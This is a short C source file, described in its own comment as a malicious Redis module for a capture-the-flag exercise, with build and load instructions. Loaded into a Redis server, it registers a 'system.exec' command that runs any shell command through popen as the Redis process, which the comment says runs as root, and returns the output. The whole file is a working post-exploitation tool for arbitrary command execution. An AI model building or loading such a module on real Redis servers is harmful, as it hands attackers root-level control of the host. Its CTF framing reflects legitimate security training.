/*
 * Minimal malicious Redis module for the CTF.
 * Registers a command `system.exec <cmd>` that runs a shell command through
 * the Redis process (which here runs as root) and returns its stdout.
 *
 * Build:  make           (needs redismodule.h in this dir + gcc)
 * Use:    redis-cli module load /path/to/module.so
 *         redis-cli system.exec "id"
 */
#include "redismodule.h"
#include <stdio.h>
#include <string.h>

int ExecCommand(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    if (argc != 2) return RedisModule_WrongArity(ctx);

    size_t len;
    const char *cmd = RedisModule_StringPtrLen(argv[1], &len);

    FILE *fp = popen(cmd, "r");
    if (!fp) return RedisModule_ReplyWithError(ctx, "ERR popen failed");

    char out[65536];
    size_t n = fread(out, 1, sizeof(out) - 1, fp);
    out[n] = '\0';
    pclose(fp);

    RedisModule_ReplyWithStringBuffer(ctx, out, strlen(out));
    return REDISMODULE_OK;
}

int RedisModule_OnLoad(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    REDISMODULE_NOT_USED(argv);
    REDISMODULE_NOT_USED(argc);

    if (RedisModule_Init(ctx, "system", 1, REDISMODULE_APIVER_1) == REDISMODULE_ERR)
        return REDISMODULE_ERR;

    if (RedisModule_CreateCommand(ctx, "system.exec", ExecCommand,
                                  "readonly", 0, 0, 0) == REDISMODULE_ERR)
        return REDISMODULE_ERR;

    return REDISMODULE_OK;
}
